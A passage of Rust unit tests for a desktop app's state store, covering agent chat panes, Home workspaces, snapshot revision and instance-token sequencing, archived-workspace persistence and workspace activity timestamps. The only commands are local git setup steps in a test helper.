    fn find_agent_chat_pane_id_walks_splits_and_skips_unbound() {
        let store = AppStateStore::default();
        let ws_id = store.snapshot().active_workspace_id.clone();
        // Two chat panes in the same surface (the second splits the first).
        let pane_a = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();
        let pane_b = store
            .create_agent_chat_pane(&ws_id.0, None, None, None, None)
            .unwrap();
        store.set_agent_chat_thread_id(&pane_a.0, Some("thread-a".into()));
        store.set_agent_chat_thread_id(&pane_b.0, Some("thread-b".into()));

        let snapshot = store.snapshot();
        let workspace = workspace_by_id(&snapshot, &ws_id);
        let root = &workspace.surfaces[0].root;

        assert_eq!(find_agent_chat_pane_id(root, "thread-a"), Some(pane_a));
        assert_eq!(find_agent_chat_pane_id(root, "thread-b"), Some(pane_b.clone()));
        // Unbound / unknown thread ids never match.
        assert_eq!(find_agent_chat_pane_id(root, "thread-c"), None);

        // Clearing a binding drops it from the walk.
        store.set_agent_chat_thread_id(&pane_b.0, None);
        let cleared = store.snapshot();
        let workspace = workspace_by_id(&cleared, &ws_id);
        assert_eq!(
            find_agent_chat_pane_id(&workspace.surfaces[0].root, "thread-b"),
            None
        );
    }

    #[test]
    fn workspace_type_serde_roundtrip_all_variants() {
        for variant in [WorkspaceType::Standard, WorkspaceType::Home] {
            let json = serde_json::to_string(&variant).unwrap();
            let back: WorkspaceType = serde_json::from_str(&json).unwrap();
            assert_eq!(variant, back, "roundtrip failed for {variant:?} ({json})");
        }
        assert_eq!(
            serde_json::to_string(&WorkspaceType::Home).unwrap(),
            "\"home\""
        );
        let retired: WorkspaceType = serde_json::from_str("\"open_flow\"").unwrap();
        assert_eq!(retired, WorkspaceType::Removed);
    }

    #[test]
    fn retired_workspace_kind_and_its_sessions_are_stripped_on_load() {
        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id;
        assert!(store.set_workspace_type(&workspace_id.0, WorkspaceType::Removed));

        let snapshot = store.snapshot();
        assert!(!snapshot.terminal_sessions.is_empty());
        let stripped = strip_removed_workspaces_from_snapshot(snapshot);

        assert!(stripped.workspaces.is_empty());
        assert!(stripped.terminal_sessions.is_empty());
        assert!(stripped.active_workspace_id.0.is_empty());
    }

    #[test]
    fn find_home_workspace_id_returns_none_when_absent() {
        let store = AppStateStore::default();
        assert!(store.find_home_workspace_id().is_none());
    }

    #[test]
    fn set_workspace_type_tags_home_and_find_returns_it() {
        let store = AppStateStore::default();
        let ws_id = store.create_empty_workspace_at_path(PathBuf::from("/tmp/home"));
        assert!(store.set_workspace_type(&ws_id.0, WorkspaceType::Home));
        assert_eq!(store.find_home_workspace_id(), Some(ws_id.0.clone()));
    }

    #[test]
    fn get_or_create_home_workspace_is_idempotent() {
        // Models the command body's state-level logic: if a Home workspace
        // exists, return it; otherwise create + tag.
        let store = AppStateStore::default();

        // First call: none exists → create and tag.
        let first = store.find_home_workspace_id().unwrap_or_else(|| {
            let id = store.create_empty_workspace_at_path(PathBuf::from("/tmp/home"));
            store.set_workspace_type(&id.0, WorkspaceType::Home);
            id.0
        });

        // Second call: the tagged workspace is returned unchanged.
        let second = store.find_home_workspace_id().unwrap_or_else(|| {
            let id = store.create_empty_workspace_at_path(PathBuf::from("/tmp/home"));
            store.set_workspace_type(&id.0, WorkspaceType::Home);
            id.0
        });
        assert_eq!(first, second, "repeat call must return the same Home id");

        // Simulate a hard-delete of the Home workspace.
        {
            let mut snap = store.inner.lock().unwrap();
            snap.workspaces.retain(|w| w.workspace_id.0 != first);
        }
        assert!(store.find_home_workspace_id().is_none());

        // Post-delete: next call creates a fresh Home with a new id.
        let third = store.find_home_workspace_id().unwrap_or_else(|| {
            let id = store.create_empty_workspace_at_path(PathBuf::from("/tmp/home"));
            store.set_workspace_type(&id.0, WorkspaceType::Home);
            id.0
        });
        assert_ne!(third, first, "post-deletion call must create a fresh id");
        assert_eq!(store.find_home_workspace_id(), Some(third));
    }

    // ── Snapshot revision ───────────────────────────────────────────

    #[test]
    fn consecutive_emitted_snapshots_carry_increasing_revisions() {
        let _revisions = revision_guard();
        // `stamped_snapshot` is the one producer of emitted snapshots, so
        // testing it covers both the direct `emit_app_state` path and the
        // coalesced `EmitDebouncer` flush.
        let store = AppStateStore::default();
        let first = store.stamped_snapshot();
        let second = store.stamped_snapshot();
        let third = store.stamped_snapshot();
        assert!(
            first.snapshot_revision < second.snapshot_revision,
            "revision must strictly increase between emits"
        );
        assert!(second.snapshot_revision < third.snapshot_revision);
        // 0 is reserved for "unrevisioned" (stored state, older payloads),
        // so the renderer can tell a stamped snapshot from a restored one.
        assert!(first.snapshot_revision > 0);
    }

    // ── Domain deltas ───────────────────────────────────────────────
    //
    // The revision counter is process-wide, so every test that consumes or
    // observes it takes [`revision_guard`] first — otherwise a parallel test
    // stamping in between turns the exact-value assertions into coin flips.

    /// Serializes the tests that consume [`SNAPSHOT_REVISION`]. Poison is
    /// ignored: a panic in one revision test must not cascade into the rest.
    fn revision_guard() -> std::sync::MutexGuard<'static, ()> {
        static GUARD: Mutex<()> = Mutex::new(());
        GUARD.lock().unwrap_or_else(|poisoned| poisoned.into_inner())
    }

    fn git_of(branch: &str, ahead: u32) -> WorkspaceGitDelta {
        WorkspaceGitDelta {
            is_git: true,
            git_branch: Some(branch.to_string()),
            git_ahead: ahead,
            git_behind: 0,
            git_additions: 0,
            git_deletions: 0,
            git_changed_files: 0,
        }
    }

    #[test]
    fn deltas_and_snapshots_share_one_increasing_revision_stream() {
        let _revisions = revision_guard();
        let store = AppStateStore::default();
        let workspace_id = store.create_workspace().0;

        let before = store.stamped_snapshot();
        let git = store
            .update_workspace_git_info_delta(&workspace_id, git_of("feature", 2))
            .expect("a first git write is a change");
        let ports = store
            .update_detected_ports_delta(vec![PortInfoSnapshot {
                port: 5173,
                pid: 42,
                process_name: "vite".to_string(),
                workspace_id: None,
                label: None,
                source: None,
            }])
            .expect("a first port list is a change");
        let after = store.stamped_snapshot();

        assert!(before.snapshot_revision < git.revision);
        assert!(git.revision < ports.revision);
        assert!(
            ports.revision < after.snapshot_revision,
            "a snapshot taken after a delta must supersede it"
        );
    }

    #[test]
    fn a_git_delta_reflects_the_state_at_its_revision() {
        let _revisions = revision_guard();
        let store = AppStateStore::default();
        let workspace_id = store.create_workspace().0;

        let delta = store
            .update_workspace_git_info_delta(&workspace_id, git_of("main", 3))
            .expect("changed");
        let AppStateDelta::WorkspaceGit {
            workspace_id: delta_id,
            git,
        } = delta.delta
        else {
            panic!("expected a WorkspaceGit delta");
        };
        assert_eq!(delta_id, workspace_id);
        assert_eq!(git.git_branch.as_deref(), Some("main"));

        // The store itself carries the same values the delta shipped, so a
        // renderer that applies the delta and a renderer that refetches a
        // snapshot land on identical state.
        let snapshot = store.snapshot();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id.0 == workspace_id)
            .expect("workspace");
        assert_eq!(workspace.git_branch.as_deref(), Some("main"));
        assert_eq!(workspace.git_ahead, 3);
    }

    #[test]
    fn an_unchanged_domain_write_produces_no_delta_and_consumes_no_revision() {
        let _revisions = revision_guard();
        let store = AppStateStore::default();
        let workspace_id = store.create_workspace().0;
        store
            .update_workspace_git_info_delta(&workspace_id, git_of("main", 0))
            .expect("first write changes");

        let before = current_revision();
        assert!(
            store
                .update_workspace_git_info_delta(&workspace_id, git_of("main", 0))
                .is_none(),
            "re-writing identical git info must not emit"
        );
        assert!(
            store.update_detected_ports_delta(Vec::new()).is_none(),
            "an unchanged (empty) port list must not emit"
        );
        assert_eq!(
            current_revision(),
            before,
            "a no-op write must not punch a hole in the delta sequence"
        );
    }

    #[test]
    fn reading_the_state_does_not_consume_a_revision() {
        let _revisions = revision_guard();
        let store = AppStateStore::default();
        let stamped = store.stamped_snapshot();
        let read = store.snapshot_at_current_revision();
        assert_eq!(
            read.snapshot_revision, stamped.snapshot_revision,
            "a fetch reports the revision it already reflects"
        );
        // What the heartbeat publishes: the counter as last handed out.
        assert!(current_revision() >= stamped.snapshot_revision);
        assert!(store.stamped_snapshot().snapshot_revision > stamped.snapshot_revision);
    }

    /// The hook endpoint re-sends the same agent session id on every event and
    /// the `clear_adapter_captures` command can fire on an already-empty
    /// session; both now emit only when they changed something.
    #[test]
    fn adapter_capture_writes_report_whether_they_changed_anything() {
        let store = AppStateStore::default();
        let snapshot = store.snapshot();
        let session_id = collect_terminal_sessions(&snapshot.workspaces[0].surfaces)[0].clone();

        assert!(store.set_terminal_adapter_capture(&session_id, "claude_session_id", "uuid-a"));
        assert!(
            !store.set_terminal_adapter_capture(&session_id, "claude_session_id", "uuid-a"),
            "re-sending the same id is not news"
        );
        assert!(store.set_terminal_adapter_capture(&session_id, "claude_session_id", "uuid-b"));
        assert!(!store.set_terminal_adapter_capture("no-such-session", "k", "v"));

        assert!(store.clear_terminal_adapter_captures(&session_id));
        assert!(
            !store.clear_terminal_adapter_captures(&session_id),
            "clearing an already-empty capture set mutates nothing"
        );
        assert!(store
            .get_terminal_adapter_captures(&session_id)
            .is_empty());
    }

    /// `emit_terminal_status` writes the session's lifecycle fields into the app
    /// state and then emits only when this reports a change, so a repeated
    /// status must not schedule a snapshot.
    #[test]
    fn a_repeated_terminal_session_status_reports_no_change() {
        let store = AppStateStore::default();
        let snapshot = store.snapshot();
        let session_id = collect_terminal_sessions(&snapshot.workspaces[0].surfaces)[0].clone();

        assert!(
            store.update_terminal_session_status(
                &session_id,
                TerminalSessionState::Exited,
                Some("exited".to_string()),
                Some(0),
            ),
            "the first transition is news"
        );
        assert!(
            !store.update_terminal_session_status(
                &session_id,
                TerminalSessionState::Exited,
                Some("exited".to_string()),
                Some(0),
            ),
            "the same status again must not emit"
        );
        assert!(
            !store.update_terminal_session_status(
                "session-that-does-not-exist",
                TerminalSessionState::Ready,
                None,
                None,
            ),
            "an unknown session mutates nothing"
        );

        let stored = store
            .snapshot()
            .terminal_sessions
            .into_iter()
            .find(|s| s.session_id.0 == session_id)
            .expect("session");
        assert_eq!(stored.state, TerminalSessionState::Exited);
        assert_eq!(stored.exit_code, Some(0));
    }

    #[test]
    fn clearing_a_transient_pane_status_yields_a_pane_status_delta() {
        let _revisions = revision_guard();
        let store = AppStateStore::default();
        let snapshot = store.snapshot();
        let workspace = &snapshot.workspaces[0];
        let session_id = collect_terminal_sessions(&workspace.surfaces)[0].clone();
        let pane_id = workspace
            .surfaces
            .iter()
            .find_map(|s| find_terminal_pane_id(&s.root, &session_id))
            .expect("terminal pane");
        store.set_pane_status(&pane_id.0, PaneStatus::Working);

        let delta = store
            .clear_transient_pane_status_by_session_delta(&session_id)
            .expect("a working pane clears");
        assert_eq!(
            delta.delta,
            AppStateDelta::PaneStatus {
                pane_id: pane_id.0.clone(),
                status: None,
            }
        );
        assert!(store.snapshot().pane_statuses.get(&pane_id.0).is_none());

        assert!(
            store
                .clear_transient_pane_status_by_session_delta(&session_id)
                .is_none(),
            "an already-idle pane has nothing to ship"
        );
    }

    #[test]
    fn stored_state_starts_unrevisioned() {
        let store = AppStateStore::default();
        assert_eq!(store.snapshot().snapshot_revision, 0);
    }

    /// The revision counter restarts at 0 every launch, so a persisted stamp
    /// would seed the restored store above the live counter and every real
    /// snapshot/delta/heartbeat after boot would read as older than the
    /// baseline a client adopted.
    #[test]
    fn persisted_state_round_trips_unrevisioned() {
        let _revisions = revision_guard();
        let store = AppStateStore::default();
        let stamped = store.stamped_snapshot();
        assert!(stamped.snapshot_revision > 0, "emitted snapshots are stamped");

        let json = serde_json::to_string(&persistable_snapshot(&stamped)).unwrap();
        let restored: AppStateSnapshot = serde_json::from_str(&json).unwrap();

        assert_eq!(restored.snapshot_revision, 0);
        // The token names the process that stamped that revision, so it has to
        // go with it. A restored snapshot carrying a live-looking token would
        // claim a baseline belonging to a process that no longer exists.
        assert_eq!(restored.snapshot_instance, "");
    }

    // ── Instance token (the live-restart web-remote freeze) ─────────
    //
    // `SNAPSHOT_REVISION` is process-lifetime and restarts at 0. A web-remote
    // browser outlives a backend restart holding a `lastSeenRevision` from the
    // dead process, so every message from the new one looked stale and the
    // page froze. The token is what makes a restart distinguishable from a
    // late/duplicate emit — it is the ONLY thing that does, since the numbers
    // alone are indistinguishable.

    #[test]
    fn every_stamped_emit_carries_the_instance_token() {
        let _revisions = revision_guard();
        let store = AppStateStore::default();
        let workspace_id = store.create_workspace().0;

        let snapshot = store.stamped_snapshot();
        assert!(!snapshot.snapshot_instance.is_empty());

        // A read-only baseline is stamped too: a resync fetch is exactly the
        // message a just-restarted client uses to rebase.
        let read = store.snapshot_at_current_revision();
        assert_eq!(read.snapshot_instance, snapshot.snapshot_instance);

        // Deltas share the counter, so they must share the token that scopes
        // it — otherwise a delta from a new process could be applied onto the
        // previous process's baseline.
        let delta = store
            .update_workspace_git_info_delta(&workspace_id, git_of("feature", 2))
            .expect("a first git write is a change");
        assert_eq!(delta.instance, snapshot.snapshot_instance);
    }

    /// One process, one token — for the whole run. A token that changed
    /// between emits would look like a restart to every client and force a
    /// full resync on each one.
    #[test]
    fn the_instance_token_is_stable_for_the_process() {
        assert_eq!(instance_token(), instance_token());
        assert!(!instance_token().is_empty());
    }

    /// The wire contract a restarted client depends on: the token survives
    /// serialization, and an OLD payload without one deserializes to the
    /// "unstamped" empty string rather than failing.
    #[test]
    fn the_instance_token_round_trips_and_is_backward_compatible() {
        let _revisions = revision_guard();
        let store = AppStateStore::default();
        let stamped = store.stamped_snapshot();
        let json = serde_json::to_string(&stamped).unwrap();
        let parsed: AppStateSnapshot = serde_json::from_str(&json).unwrap();
        assert_eq!(parsed.snapshot_instance, stamped.snapshot_instance);

        let heartbeat = RevisionHeartbeat {
            revision: 7,
            instance: instance_token().to_string(),
        };
        let json = serde_json::to_string(&heartbeat).unwrap();
        assert_eq!(
            serde_json::from_str::<RevisionHeartbeat>(&json).unwrap(),
            heartbeat
        );

        // An older backend's payloads carry neither field.
        let legacy: RevisionHeartbeat =
            serde_json::from_str(r#"{"revision":3}"#).unwrap();
        assert_eq!(legacy.instance, "");
        let legacy_delta: RevisionedDelta = serde_json::from_str(
            r#"{"revision":3,"delta":{"domain":"detected_ports","ports":[]}}"#,
        )
        .unwrap();
        assert_eq!(legacy_delta.instance, "");
    }

    /// What boot actually does: seed the store from `layout.json`, then serve
    /// the first read to the renderer / web client. That baseline has to sit in
    /// the same sequence as the deltas that follow it, not at the persisted
    /// number.
    #[test]
    fn boot_seeded_snapshot_reads_the_live_revision() {
        let _revisions = revision_guard();
        let store = AppStateStore::default();
        let stamped = store.stamped_snapshot();
        let persisted: AppStateSnapshot =
            serde_json::from_str(&serde_json::to_string(&persistable_snapshot(&stamped)).unwrap())
                .unwrap();

        store.replace_snapshot(persisted);
        let seeded = store.snapshot_at_current_revision();

        assert_eq!(seeded.snapshot_revision, current_revision());
        assert!(
            store.stamped_snapshot().snapshot_revision > seeded.snapshot_revision,
            "the next emit must be newer than the boot baseline",
        );
    }

    #[test]
    fn snapshot_revision_deserializes_from_a_payload_without_the_field() {
        // Old layout.json files predate the field; they must still load.
        let mut json = serde_json::to_value(AppStateStore::default().snapshot()).unwrap();
        json.as_object_mut().unwrap().remove("snapshot_revision");
        let restored: AppStateSnapshot = serde_json::from_value(json).unwrap();
        assert_eq!(restored.snapshot_revision, 0);
    }

    // ── Narrow accessors ────────────────────────────────────────────

    #[test]
    fn workspace_cwd_reads_one_path_without_a_full_snapshot() {
        let store = AppStateStore::default();
        let id = store.create_empty_workspace_at_path(PathBuf::from("/tmp/narrow"));
        assert_eq!(
            store.workspace_cwd(&id.0).as_deref(),
            Some("/tmp/narrow"),
            "must return the workspace's own cwd"
        );
        assert_eq!(store.workspace_cwd("no-such-workspace"), None);
    }
}

#[cfg(test)]
mod archived_workspace_tests {
    //! Coverage for the workspace-archive state layer: entry
    //! add/dedupe/remove semantics and — critically — snapshot serde
    //! backward compatibility, since `archived_workspaces` piggybacks on
    //! the persisted layout.json and MUST NOT break loading of files
    //! written before the field existed.

    use super::*;

    fn sample_entry(cwd: &str, worktree_path: Option<&str>) -> ArchivedWorkspaceSnapshot {
        ArchivedWorkspaceSnapshot {
            archive_id: uuid::Uuid::new_v4().to_string(),
            workspace_id: "workspace-1".into(),
            title: "My branch".into(),
            cwd: cwd.to_string(),
            worktree_path: worktree_path.map(str::to_string),
            project_root: Some("/tmp/repo".into()),
            project_uid: None,
            workspace_kind: Some(if worktree_path.is_some() {
                "worktree".into()
            } else {
                "main".into()
            }),
            git_branch: Some("feature/x".into()),
            protected: false,
            is_git: true,
            pinned_at: None,
            parent_workspace_id: None,
            archived_at: 1_700_000_000,
        }
    }

    #[test]
    fn add_archived_workspace_appends_entry() {
        let store = AppStateStore::default();
        let entry = sample_entry("/tmp/repo/wt", Some("/tmp/repo/wt"));
        let archive_id = entry.archive_id.clone();
        store.add_archived_workspace(entry);

        let snap = store.snapshot();
        assert_eq!(snap.archived_workspaces.len(), 1);
        assert_eq!(snap.archived_workspaces[0].archive_id, archive_id);
    }

    #[test]
    fn add_archived_workspace_dedupes_on_location() {
        // Re-archiving the same on-disk location must replace the stale
        // entry, not accumulate ghosts — the dedupe key is the
        // (cwd, worktree_path) pair, NOT the workspace id (which changes
        // on every archive/restore cycle).
        let store = AppStateStore::default();
        let first = sample_entry("/tmp/repo/wt", Some("/tmp/repo/wt"));
        let second = sample_entry("/tmp/repo/wt", Some("/tmp/repo/wt"));
        let second_id = second.archive_id.clone();
        store.add_archived_workspace(first);
        store.add_archived_workspace(second);

        let snap = store.snapshot();
        assert_eq!(
            snap.archived_workspaces.len(),
            1,
            "same-location entries must dedupe to the newest"
        );
        assert_eq!(snap.archived_workspaces[0].archive_id, second_id);
    }

    #[test]
    fn add_archived_workspace_keeps_distinct_locations() {
        // A root-checkout entry (worktree_path=None) and a worktree
        // entry that happens to share the cwd string are DIFFERENT
        // locations — the pair key must keep both.
        let store = AppStateStore::default();
        store.add_archived_workspace(sample_entry("/tmp/repo", None));
        store.add_archived_workspace(sample_entry("/tmp/repo", Some("/tmp/repo/wt")));
        store.add_archived_workspace(sample_entry("/tmp/other", None));

        assert_eq!(store.snapshot().archived_workspaces.len(), 3);
    }

    #[test]
    fn remove_archived_workspace_returns_entry_and_errors_on_unknown() {
        let store = AppStateStore::default();
        let entry = sample_entry("/tmp/repo/wt", Some("/tmp/repo/wt"));
        let archive_id = entry.archive_id.clone();
        store.add_archived_workspace(entry);

        let removed = store
            .remove_archived_workspace(&archive_id)
            .expect("existing entry must remove");
        assert_eq!(removed.archive_id, archive_id);
        assert!(store.snapshot().archived_workspaces.is_empty());

        let err = store
            .remove_archived_workspace(&archive_id)
            .expect_err("second removal must error");
        assert!(
            err.contains("No archived workspace"),
            "unexpected error string: {err}"
        );
    }

    #[test]
    fn build_archive_entry_copies_workspace_metadata() {
        let store = AppStateStore::default();
        let ws_id = store.create_workspace_at_path(PathBuf::from("/tmp/archive-build"));
        store
            .set_workspace_pinned(&ws_id.0, true)
            .expect("workspace exists");
        let snapshot = store.snapshot();
        let ws = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == ws_id)
            .expect("workspace exists");

        let entry = build_archive_entry(ws);
        assert!(!entry.archive_id.is_empty(), "archive_id must be generated");
        assert_ne!(
            entry.archive_id, entry.workspace_id,
            "archive identity must be distinct from the workspace id"
        );
        assert_eq!(entry.workspace_id, ws.workspace_id.0);
        assert_eq!(entry.title, ws.title);
        assert_eq!(entry.cwd, ws.cwd);
        assert_eq!(entry.worktree_path, ws.worktree_path);
        assert_eq!(entry.protected, ws.protected);
        assert_eq!(entry.pinned_at, ws.pinned_at);
        assert!(entry.archived_at > 0, "archived_at must be a real timestamp");
    }

    #[test]
    fn restore_workspace_pinned_at_replays_the_archived_timestamp() {
        // The unarchive path's contract: a workspace that was pinned when it
        // was archived comes back pinned *at the moment the user pinned it*,
        // not at the moment they restored it. `set_workspace_pinned` cannot
        // express this — it always stamps now — so the round trip goes
        // through the verbatim setter.
        let store = AppStateStore::default();
        let ws_id = store.create_workspace_at_path(PathBuf::from("/tmp/archive-restore-pin"));
        store
            .set_workspace_pinned(&ws_id.0, true)
            .expect("workspace exists");

        let pinned_at_of = |id: &WorkspaceId| -> Option<i64> {
            store
                .snapshot()
                .workspaces
                .iter()
                .find(|w| w.workspace_id == *id)
                .expect("workspace exists")
                .pinned_at
        };

        let entry = {
            let snapshot = store.snapshot();
            let ws = snapshot
                .workspaces
                .iter()
                .find(|w| w.workspace_id == ws_id)
                .expect("workspace exists");
            build_archive_entry(ws)
        };
        let original_pinned_at = entry.pinned_at.expect("archived entry keeps the pin");

        // Simulate the restore landing on a fresh, unpinned workspace.
        store
            .set_workspace_pinned(&ws_id.0, false)
            .expect("workspace exists");
        assert_eq!(pinned_at_of(&ws_id), None);

        assert_eq!(
            store.restore_workspace_pinned_at(&ws_id.0, entry.pinned_at),
            Ok(true),
            "restoring a pin onto an unpinned workspace is a real change"
        );
        assert_eq!(
            pinned_at_of(&ws_id),
            Some(original_pinned_at),
            "restore must replay the archived timestamp, not stamp a new one"
        );

        // Idempotent: re-running the restore emits nothing and rewrites
        // nothing, matching `set_workspace_pinned`'s contract.
        assert_eq!(
            store.restore_workspace_pinned_at(&ws_id.0, entry.pinned_at),
            Ok(false)
        );
        assert_eq!(pinned_at_of(&ws_id), Some(original_pinned_at));

        assert!(store
            .restore_workspace_pinned_at("workspace-does-not-exist", Some(1))
            .is_err());
    }

    #[test]
    fn snapshot_without_archived_workspaces_field_still_deserializes() {
        // Backward compat: layout.json files written before the archive
        // feature have no `archived_workspaces` key. Simulate one by
        // serializing a current snapshot and deleting the key.
        let snapshot = default_app_state();
        let mut value = serde_json::to_value(&snapshot).expect("serialize snapshot");
        let map = value.as_object_mut().expect("snapshot serializes to object");
        assert!(
            map.remove("archived_workspaces").is_some(),
            "current snapshots must serialize the field (so it persists)"
        );

        let restored: AppStateSnapshot =
            serde_json::from_value(value).expect("old-shape snapshot must deserialize");
        assert!(
            restored.archived_workspaces.is_empty(),
            "missing field must default to an empty archive list"
        );
    }

    #[test]
    fn archived_entries_round_trip_through_snapshot_serde() {
        // The persistence path serializes the WHOLE snapshot; entries
        // must survive the round trip byte-for-byte in the fields that
        // matter for restore.
        let store = AppStateStore::default();
        let mut archived = sample_entry("/tmp/repo/wt", Some("/tmp/repo/wt"));
        archived.pinned_at = Some(1_700_000_000_123);
        store.add_archived_workspace(archived);
        let snapshot = store.snapshot();

        let json = serde_json::to_string(&snapshot).expect("serialize");
        let restored: AppStateSnapshot = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(restored.archived_workspaces.len(), 1);
        let entry = &restored.archived_workspaces[0];
        assert_eq!(entry.cwd, "/tmp/repo/wt");
        assert_eq!(entry.worktree_path.as_deref(), Some("/tmp/repo/wt"));
        assert_eq!(entry.git_branch.as_deref(), Some("feature/x"));
        assert_eq!(entry.pinned_at, Some(1_700_000_000_123));
        assert_eq!(entry.archived_at, 1_700_000_000);
    }
}

/// Coverage for the backend-owned workspace activity stamps
/// (`last_active_at` / `last_visited_at`) that the sidebar's idle sweep
/// reads: who stamps them, that they persist, and that the boot backfill
/// dates old workspaces without ever inventing a timestamp.
#[cfg(test)]
mod workspace_activity_tests {
    use super::*;

    /// Initialize a repo whose single commit is dated `unix_seconds`, so a
    /// test can tell a commit-derived stamp apart from the directory mtime
    /// (which is unavoidably "now").
    fn init_repo_committed_at(dir: &Path, unix_seconds: i64) {
        let date = format!("{unix_seconds} +0000");
        let run = |args: &[&str]| {
            let output = std::process::Command::new("git")
                .args(args)
                .current_dir(dir)
                .env("GIT_AUTHOR_DATE", &date)
                .env("GIT_COMMITTER_DATE", &date)
                .output()
                .expect("git is available in tests");
            assert!(
                output.status.success(),
                "git {args:?} failed: {}",
                String::from_utf8_lossy(&output.stderr)
            );
        };
        run(&["init"]);
        run(&[
            "-c",
            "user.name=Test",
            "-c",
            "user.email=test@test.com",
            "-c",
            "commit.gpgsign=false",
            "commit",
            "--allow-empty",
            "-m",
            "seed",
        ]);
    }

    /// The active workspace of a freshly built default store, cloned out
    /// so assertions don't hold the state lock.
    fn active_workspace_of(store: &AppStateStore) -> WorkspaceSnapshot {
        let snapshot = store.snapshot();
        snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id == snapshot.active_workspace_id)
            .cloned()
            .expect("the default store always has an active workspace")
    }

    /// A store holding two workspaces with the first one active, so a
    /// switch has both an incoming and an outgoing side. Every creation
    /// path activates what it creates, hence the explicit switch back.
    fn store_with_two_workspaces() -> (AppStateStore, WorkspaceId, WorkspaceId) {
        let store = AppStateStore::default();
        let first = store.snapshot().active_workspace_id.clone();
        let second = store.create_empty_workspace_at_path(PathBuf::from("/tmp"));
        assert!(store.activate_workspace(&first.0));
        (store, first, second)
    }

    /// Wipe every visit stamp so an assertion can only pass on a stamp the
    /// call under test wrote.
    fn clear_visit_stamps(store: &AppStateStore) {
        let mut snapshot = store.snapshot();
        for workspace in snapshot.workspaces.iter_mut() {
            workspace.last_visited_at = None;
        }
        store.replace_snapshot(snapshot);
    }

    /// Point the default store's single workspace at `cwd` with no
    /// activity stamp — the shape a workspace persisted before the field
    /// existed loads in.
    fn store_with_unstamped_workspace(cwd: &str) -> AppStateStore {
        let store = AppStateStore::default();
        let mut snapshot = store.snapshot();
        snapshot.workspaces[0].cwd = cwd.to_string();
        snapshot.workspaces[0].worktree_path = None;
        snapshot.workspaces[0].project_root = None;
        snapshot.workspaces[0].last_active_at = None;
        store.replace_snapshot(snapshot);
        store
    }

    #[test]
    fn non_idle_pane_status_stamps_workspace_activity() {
        let store = AppStateStore::default();
        let pane_id = store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id
            .clone();

        // Start from "never active" so the assertion cannot pass on the
        // create-time stamp.
        let mut snapshot = store.snapshot();
        snapshot.workspaces[0].last_active_at = None;
        store.replace_snapshot(snapshot);

        // Idle is the absence of work — it must not stamp.
        store.set_pane_status(&pane_id.0, PaneStatus::Idle);
        assert_eq!(active_workspace_of(&store).last_active_at, None);

        let before = current_time_ms_signed();
        store.set_pane_status(&pane_id.0, PaneStatus::Working);
        let stamped = active_workspace_of(&store)
            .last_active_at
            .expect("working must stamp the owning workspace");
        assert!(stamped >= before);

        // Permission and Review are equally "the agent did something".
        for status in [PaneStatus::Permission, PaneStatus::Review] {
            let mut snapshot = store.snapshot();
            snapshot.workspaces[0].last_active_at = None;
            store.replace_snapshot(snapshot);
            store.set_pane_status(&pane_id.0, status.clone());
            assert!(
                active_workspace_of(&store).last_active_at.is_some(),
                "{status:?} must stamp activity"
            );
        }
    }

    #[test]
    fn thread_status_transition_stamps_workspace_activity() {
        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id.clone();
        let pane_id = store
            .create_agent_chat_pane(&workspace_id.0, None, None, None, None)
            .unwrap();
        store.set_agent_chat_thread_id(&pane_id.0, Some("thread-activity".into()));

        let mut snapshot = store.snapshot();
        snapshot.workspaces[0].last_active_at = None;
        store.replace_snapshot(snapshot);

        assert!(store.set_pane_status_by_thread("thread-activity", PaneStatus::Working));
        assert!(
            active_workspace_of(&store).last_active_at.is_some(),
            "a chat pane going to work must stamp its workspace"
        );
    }

    #[test]
    fn activating_a_workspace_stamps_last_visited() {
        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id.clone();

        let mut snapshot = store.snapshot();
        snapshot.workspaces[0].last_visited_at = None;
        snapshot.workspaces[0].last_active_at = None;
        store.replace_snapshot(snapshot);

        let before = current_time_ms_signed();
        assert!(store.activate_workspace(&workspace_id.0));

        let workspace = active_workspace_of(&store);
        assert!(
            workspace.last_visited_at.expect("visit must stamp") >= before,
            "activating must record the visit"
        );
        assert_eq!(
            workspace.last_active_at, None,
            "looking at a workspace is not the agent working in it"
        );
    }

    #[test]
    fn switching_away_stamps_the_outgoing_workspace_as_visited() {
        // The workspace you just watched must not turn unread the instant
        // you leave it: the pane writers stamp `last_active_at` while it is
        // focused, so the visit has to be extended to the moment of leaving.
        let (store, first, second) = store_with_two_workspaces();
        clear_visit_stamps(&store);

        let before = current_time_ms_signed();
        assert!(store.activate_workspace(&second.0));

        let snapshot = store.snapshot();
        let outgoing = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == first)
            .expect("the workspace we switched away from");
        assert!(
            outgoing.last_visited_at.expect("leaving must stamp") >= before,
            "switching away has to close out the visit on the workspace being left"
        );
        let incoming = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == second)
            .expect("the workspace we switched to");
        assert!(incoming.last_visited_at.is_some());
    }

    #[test]
    fn reactivating_the_open_workspace_stamps_it_once_and_leaves_others_alone() {
        let (store, first, second) = store_with_two_workspaces();
        clear_visit_stamps(&store);

        // Activating the already-active workspace has no outgoing side —
        // it must not stamp the workspace the user is *not* in.
        assert!(store.activate_workspace(&first.0));
        let snapshot = store.snapshot();
        assert!(
            snapshot
                .workspaces
                .iter()
                .find(|w| w.workspace_id == first)
                .unwrap()
                .last_visited_at
                .is_some(),
            "the workspace being activated is always stamped"
        );
        assert_eq!(
            snapshot
                .workspaces
                .iter()
                .find(|w| w.workspace_id == second)
                .unwrap()
                .last_visited_at,
            None,
            "a re-activation must not backdate a visit to some other workspace"
        );
    }

    #[test]
    fn activating_with_no_previous_workspace_stamps_only_the_target() {
        // First activation of a session (or after the active id was cleared)
        // names no outgoing workspace — the lookup must simply find nothing.
        let store = AppStateStore::default();
        let workspace_id = store.snapshot().active_workspace_id.clone();
        let mut snapshot = store.snapshot();
        snapshot.active_workspace_id = WorkspaceId(String::new());
        snapshot.workspaces[0].last_visited_at = None;
        store.replace_snapshot(snapshot);

        assert!(store.activate_workspace(&workspace_id.0));
        assert!(active_workspace_of(&store).last_visited_at.is_some());
    }

